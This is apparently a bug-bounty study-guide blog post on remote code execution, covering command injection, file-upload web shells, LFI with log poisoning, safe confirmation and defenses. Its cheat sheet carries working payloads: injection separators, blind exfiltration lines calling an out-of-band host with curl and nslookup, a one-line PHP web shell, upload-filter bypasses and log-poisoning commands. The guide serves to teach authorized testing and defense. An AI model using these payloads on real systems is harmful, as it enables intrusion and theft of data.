---
mermaid: true
title: "Bug Bounty Bootcamp: Part 18 - Remote Code Execution"
date: 2027-01-01 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, rce, command-injection, file-upload, web-security, vickie-li]
description: "The most severe outcome, and the roads to it. A study guide built from Chapter 18 of Vickie Li's Bug Bounty Bootcamp: what remote code execution is, direct command injection, and the indirect paths — file upload to web shell, path traversal + LFI, insecure deserialization, SSTI, SQLi, and known-CVE exploitation. How to find, confirm safely (out-of-band), and escalate, plus the layered defenses. Expanded with diagrams and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-18-cover.png
  alt: "Bug Bounty Bootcamp Part 18 - Remote Code Execution"
series: "Bug Bounty Bootcamp"
toc: true
---

**Remote Code Execution (RCE)** is the top of the severity ladder: the ability to run your own commands on the target's server. Sometimes it's direct — an input flows into a shell call. More often it's the *end* of a chain: a file upload that becomes a web shell, a traversal that reads then writes code, a deserialization or template bug that reaches an exec sink. This part surveys the roads to RCE, how to find and confirm them **safely**, how to escalate, and how defenders cut them off.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- **RCE** means running arbitrary commands/code on the server — almost always **critical**.
- **Direct** RCE: user input reaches a system/shell call (**command injection**) or a code-eval function.
- **Indirect** RCE is more common — reached via **file upload → web shell**, **path traversal/LFI**, **insecure deserialization**, **SSTI**, privileged **SQLi**, or **known CVEs** in exposed software.
- Confirm RCE **safely** with a benign, observable proof: an **out-of-band callback** (DNS/HTTP) or a trivial, reversible command — never destructive actions.
- Command injection bypasses use shell metacharacters (`;`, `|`, `&&`, `$()`, backticks) and filter evasions.
- Escalate by establishing reliable execution, then (within program rules) demonstrating impact — host identity, limited file read — and stop.
- Defenses: avoid shelling out, use safe APIs with no shell, validate/upload-harden, patch, sandbox, and run least-privilege.

---

## What is RCE, and what are the paths to it?

RCE is any bug that ends with your code running server-side. Map the roads:

```mermaid
flowchart TD
    RCE["Remote Code Execution"] --> DIRECT["Direct"]
    RCE --> INDIRECT["Indirect (chains)"]
    DIRECT --> CMD["Command injection<br/>(input -> shell)"]
    DIRECT --> EVAL["Code eval (eval/exec, unsafe APIs)"]
    INDIRECT --> UPLOAD["File upload -> web shell"]
    INDIRECT --> LFI["Path traversal / LFI + log poisoning"]
    INDIRECT --> DESER["Insecure deserialization (Part 14)"]
    INDIRECT --> SSTI2["Template injection (Part 16)"]
    INDIRECT --> SQLI2["Privileged SQLi (Part 11)"]
    INDIRECT --> CVE["Known CVE in exposed software"]
```

Most of these have their own part in this series; here we focus on the two "native" RCE paths — command injection and file-upload shells — and how to think about RCE as a destination.

---

## How does command injection work?

When an app builds an OS command from user input — `ping <host>`, `convert <file>`, a backup script — and doesn't neutralize shell metacharacters, you can append your own command.

```
Input:  127.0.0.1; id
Command: ping 127.0.0.1; id      # runs ping, then 'id'
```

| Operator | Effect |
| --- | --- |
| `;` | Run next command (sequential) |
| `|` / `||` | Pipe / run if previous fails |
| `&&` / `&` | Run if previous succeeds / background |
| `$(...)` / `` `...` `` | Command substitution |
| newline | Statement separator |

**Blind command injection** (no output returned) is confirmed out-of-band: `; nslookup xyz.collaborator.net` or `; curl http://collaborator/$(whoami)` — a callback proves execution and can even exfiltrate a word of output via the subdomain.

```mermaid
flowchart LR
    IN["Input into command"] --> META["Inject ; | && $() backticks"]
    META --> OUT{"Output visible?"}
    OUT -->|"Yes"| INB["Read command output"]
    OUT -->|"No"| OOB["Blind: force DNS/HTTP callback"]
    INB --> CONF["RCE confirmed"]
    OOB --> CONF
```

> **Confirm with the safest possible command.** `id`, `whoami`, `hostname`, or a DNS callback prove execution without touching data or stability. Never demonstrate RCE with destructive or persistence-establishing commands on a live target — the proof you need is "a command ran," nothing more.
{: .prompt-warning }

---

## How does a file upload become a web shell?

If an app lets you upload a file and later serves/executes it, uploading server-side code (a `.php`, `.jsp`, `.aspx` shell) that you can then request gives you execution.

```mermaid
flowchart LR
    UP["Upload shell.php"] --> STORE["Stored in a served, executable dir"]
    STORE --> REQ["Request /uploads/shell.php?cmd=id"]
    REQ --> EXEC["Server executes -> RCE"]
```

Apps try to block this; common bypasses (see the file-upload hunting checklist):

- **Extension tricks** — `shell.php.jpg`, `shell.pHp`, double extensions, trailing dot/space, `.phtml`/`.php5`.
- **Content-type/magic-byte spoofing** — valid image header prepended to code (polyglot).
- **`.htaccess` upload** — re-enable execution for an allowed extension.
- **Path traversal in filename** — write outside the intended directory into a served/executable one.
- **SVG/HTML** — not RCE but stored XSS; worth noting while testing uploads.

The two conditions both matter: the file must be **stored as code** *and* **reachable where the server executes it**. An upload you can't reach, or that lands in a non-executing store (e.g. object storage served as static), isn't RCE by itself.

---

## How do path traversal and LFI reach RCE?

**Path traversal** (`../../etc/passwd`) reads files outside the intended directory. **Local File Inclusion** goes further — the app *includes/executes* a file whose path you influence. LFI becomes RCE when you can get code into a file the app will include:

- **Log poisoning** — inject PHP into a log (via `User-Agent`), then include the log file.
- **Session/upload files** — write code into a predictable session or uploaded file, then include it.
- **PHP wrappers** — `php://filter`/`data://`/`expect://` depending on configuration.

```mermaid
flowchart LR
    LFI["LFI: app includes attacker-influenced path"] --> SEED["Get code into an includable file<br/>(log/session/upload)"]
    SEED --> INC["Include it"]
    INC --> RCE2["Code runs -> RCE"]
```

---

## How do you escalate and report RCE?

```mermaid
flowchart LR
    EXEC["Confirmed execution"] --> IDENT["Identify: whoami, hostname, OS"]
    IDENT --> SCOPE["Assess privilege + reach (within rules)"]
    SCOPE --> STOP["Document minimal proof, STOP"]
    STOP --> REPORT["Report: path, payload, callback/output, impact"]
```

RCE is already critical — you don't need to go far. Establish that execution is reliable, capture a minimal proof (callback, `id`/`hostname` output), note the obvious blast radius (what the account can reach), and **stop**. Do not pivot into the internal network, read customer data, or install anything unless the program's rules explicitly permit it — and even then, minimally. Over-exploitation turns a clean critical report into a potential incident.

> **The impact is understood; the risk is yours to contain.** For RCE, the fastest path to a great report is a tiny, safe proof plus a clear description of what an attacker *could* do — not an actual demonstration of doing it. Respect the rules of engagement to the letter.
{: .prompt-tip }

---

## How is RCE prevented?

```mermaid
flowchart TD
    APP["Application"] --> NOSHELL["Don't invoke a shell;<br/>use safe APIs + arg arrays"]
    APP --> UPLOADH["Upload hardening: type allowlist,<br/>store outside webroot, no execution"]
    APP --> INPUTS["Validate/canonicalize paths (no traversal)"]
    APP --> PATCH["Patch software (kill known CVEs)"]
    NOSHELL --> DEF["Least privilege + sandbox/containers"]
    UPLOADH --> DEF
    INPUTS --> DEF
    PATCH --> DEF
```

- **Avoid shelling out.** Use language/library APIs that take argument arrays (no shell interpretation); never concatenate input into a command string.
- **Harden uploads.** Allowlist types, rename files, store outside the webroot in a location the server won't execute, and serve downloads without execution.
- **Canonicalize and confine paths** to prevent traversal/LFI; disable dangerous include/eval patterns.
- **Patch aggressively.** Many RCEs are known CVEs in exposed software — keep everything updated.
- **Contain the blast radius** with least privilege, sandboxing, and container isolation.

---

## Tools of the Trade

| Tool | Role |
| --- | --- |
| **Burp Repeater + interactsh** | Manual injection + out-of-band confirmation of blind RCE |
| **commix** | Automated command-injection detection/exploitation |
| **nuclei** | Templated detection of known-CVE RCEs on exposed software |
| **ffuf + upload fuzzing** | File-upload extension/bypass discovery |
| **weevely / custom shells** | Generate stealthy PHP web shells (lab/authorized use) |
| **tplmap, ysoserial, sqlmap** | Indirect RCE via SSTI / deserialization / SQLi |
| **LinPEAS / pspy** | Post-exploitation enumeration (only if program allows) |

```mermaid
flowchart LR
    SURF["Input into cmd / upload / include"] --> TEST["Inject metachars / upload shell / LFI seed"]
    TEST --> OOB{"Output or OOB callback?"}
    OOB -->|"visible"| READ["Read id/hostname"]
    OOB -->|"blind"| CB["interactsh / commix confirms"]
    READ --> PROOF["Minimal safe proof -> STOP"]
    CB --> PROOF
    PROOF --> REPORT["Report path + payload + impact"]
```

> **commix for speed, Repeater for proof.** Let `commix` find and confirm the injection quickly, but reproduce the core by hand with a benign `id`/`nslookup` so your report explains exactly which parameter and payload achieved execution.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

Command-injection operators and blind OOB confirmation:

```bash
# separators (append to a param that reaches a shell)
;id    |id    ||id    &&id    `id`    $(id)    %0aid

# blind: force a callback / exfil one word via subdomain
;nslookup `whoami`.x.oast.fun
;curl http://x.oast.fun/$(id|base64)

# automated
commix -u 'https://target/ping?host=127.0.0.1' --level 2
```

File-upload → web shell (confirm it executes where served):

```php
<?php system($_GET['c']); ?>        // shell.php  -> /uploads/shell.php?c=id
```

```
# bypass ideas when filtered
shell.php.jpg   shell.pHp   shell.phtml   shell.php%00.jpg   shell.php;.jpg
# plus: magic-byte polyglot (GIF89a header), .htaccess to re-enable exec
```

LFI → RCE via log poisoning:

```bash
# 1) poison a log with PHP via a header
curl https://target/ -A '<?php system($_GET["c"]); ?>'
# 2) include the log through the LFI param
curl 'https://target/?page=../../../../var/log/apache2/access.log&c=id'
```

Known-CVE pass (many RCEs are just outdated software):

```bash
cat live.txt | nuclei -tags rce,cve -severity critical,high
```

> Prove with `id`/`hostname`/a DNS callback, then stop. Do not pivot, read data, or install anything unless the program's rules explicitly permit it.
{: .prompt-warning }

---

## Good Practice and Common Pitfalls

- **Treat RCE as a destination** — most of your other findings (upload, deserialization, SSTI, SQLi, LFI) are roads to it.
- **Confirm blind execution out-of-band** — don't conclude "no RCE" because output isn't reflected.
- **Verify both conditions for upload RCE** — stored as code *and* executed where served.
- **Use the safest proof** (`id`, DNS callback) and **stop at confirmation**.
- **Follow rules of engagement precisely** — RCE is exactly where over-testing becomes an incident.
- **Report reproducibly** — the vulnerable request, exact payload, the proof, and the realistic impact.

---

## Hands-On Practice

- Complete PortSwigger Academy **OS command injection** labs, including blind injection confirmed via out-of-band DNS/HTTP.
- In a file-upload lab, get a web shell executed and run `id`, then note which upload defense you bypassed.
- Reproduce an **LFI → RCE** via log poisoning in a deliberately vulnerable app.
- Demonstrate a benign out-of-band callback from a command-injection point without reading any data.
- Fix a vulnerable feature by switching to a no-shell argument-array API and verify metacharacters no longer execute.

---

## Frequently Asked Questions

**What's the difference between direct and indirect RCE?**  
Direct RCE is when user input flows into a command or code-evaluation call — classic OS command injection where you append shell metacharacters, or an unsafe `eval`/`exec`. Indirect RCE is the end of a chain: a file upload that becomes an executable web shell, a path traversal that escalates to local file inclusion and log poisoning, an insecure deserialization or template injection that reaches an exec sink, or a privileged SQL injection that runs OS commands. In practice most RCE in bug bounty is indirect, assembled from other primitives.

**How do I confirm RCE without harming the target?**  
Use the smallest, safest proof that shows a command ran. Harmless identity commands like `id`, `whoami`, or `hostname` produce output that proves execution. For blind cases, force an out-of-band callback — `nslookup`/`curl` to your Burp Collaborator — which confirms execution and can even exfiltrate a single word of output through a subdomain. Never demonstrate with destructive commands, data reads, or persistence; the proof you need is simply that arbitrary code executed.

**When does a file upload actually count as RCE?**  
Two conditions must hold: the file must be stored as server-executable code (a `.php`/`.jsp`/`.aspx` shell or equivalent), and it must be reachable at a location where the server will execute it. An upload that you can't request back, or that lands in static object storage served without execution, isn't RCE on its own — though it may still be stored XSS (SVG/HTML) or another issue. Prove RCE by uploading a shell, bypassing the app's type checks, requesting it, and observing command output.

**How does local file inclusion turn into code execution?**  
LFI lets you make the application include and execute a file whose path you influence. To reach RCE you first get your code into a file the app will include: poison a log file by sending a payload in a header like `User-Agent`, write code into a predictable session or uploaded file, or use a PHP wrapper if the configuration allows it. Then you point the inclusion at that file, and the seeded code runs server-side.

**I have RCE on a bug bounty target — how far should I go?**  
As little as possible. RCE is already the top severity, so you don't need to escalate for the report's sake. Capture a minimal, safe proof (a callback or `id`/`hostname` output), note the obvious blast radius conceptually, and stop. Do not pivot into the internal network, access customer data, or install tooling unless the program's rules explicitly permit demonstrating that, and even then keep it minimal. Over-exploitation can convert a clean critical finding into a security incident and violate the rules of engagement.

---

## Related

- **[Part 17: Application Logic Errors and Broken Access Control](/posts/bug-bounty-bootcamp-part-17-application-logic-errors-and-broken-access-control/)** — the previous part.
- **[Part 14: Insecure Deserialization](/posts/bug-bounty-bootcamp-part-14-insecure-deserialization/)** and **[Part 16: Template Injection](/posts/bug-bounty-bootcamp-part-16-template-injection/)** — two major indirect roads to RCE.
- **[Part 11: SQL Injection](/posts/bug-bounty-bootcamp-part-11-sql-injection/)** — privileged SQLi as another path.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — Command Injection](https://book.hacktricks.xyz/pentesting-web/command-injection) — separators, blind confirmation, bypasses.
* [PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection) · [Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
* [GTFOBins](https://gtfobins.github.io/) — turning allowed binaries into execution/escalation.
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — disclosed RCE reports and chains.
* [OWASP — Command Injection](https://owasp.org/www-community/attacks/Command_Injection) · [OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
* [OWASP — File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
* [PortSwigger — OS command injection](https://portswigger.net/web-security/os-command-injection) · [File path traversal](https://portswigger.net/web-security/file-path-traversal)
* [CWE-78: OS Command Injection](https://cwe.mitre.org/data/definitions/78.html) · [CWE-94: Code Injection](https://cwe.mitre.org/data/definitions/94.html)

---

RCE is about commands on the *server*. The next part returns to the browser's trust model and the bugs that bend it: **Same-Origin Policy Vulnerabilities** — CORS misconfigurations, cross-window messaging flaws, and the ways isolation between origins breaks down.
